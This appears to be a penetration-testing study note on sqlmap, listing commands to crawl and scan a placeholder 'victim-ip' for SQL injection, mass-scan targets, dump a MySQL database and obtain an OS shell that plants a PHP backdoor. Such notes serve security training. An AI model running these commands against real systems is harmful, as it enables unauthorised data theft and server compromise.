## Goals
* Automated check for sql injection vulnerabilities
* Prohibited in exam.

## SQLMAP
Ref:
* https://www.scanforsecurity.com/scanning-techniques/sqlmap-advanced-guide.html

### Scan target
Notes:
* For long URLs, put '' : sqlmap -u 'http://victim-ip'

* Scan GET URLs: sqlmap -u http://victim-ip --crawl=3 --batch --threads=5
* Scan GET URLs and forms: sqlmap -u http://victim-ip --crawl=3 --batch --forms --threads=5
* SQL injection points: /root/.sqlmap/output/result*
![image](https://user-images.githubusercontent.com/55306768/70891855-aa806080-201a-11ea-811a-66836df7ff9f.png)
* Dump result is at /root/.sqlmap/output/victim-ip/dump
* --batch uses default answer without asking.
* --threads=THREADS

![image](https://user-images.githubusercontent.com/55306768/70881230-75feab80-1ffe-11ea-8889-fbadfc95471b.png)

### Mass scan
* sqlmap -m sqlmap-target.txt  --crawl=3 --batch --forms --threads=10
* sqlmap-target.txt is http://ip1 for each line.

### Dump database
* sqlmap -u http://victim-ip/comment.php?id=738 --dbms=mysql --dump --threads=5

### Get shell
* sqlmap -u http://victim-ip/comment.php?id=738 --dbms=mysql --os-shell
* Actually create PHP backdoor
![image](https://user-images.githubusercontent.com/55306768/70893135-1237ab00-201d-11ea-96a7-380babb90ac8.png)
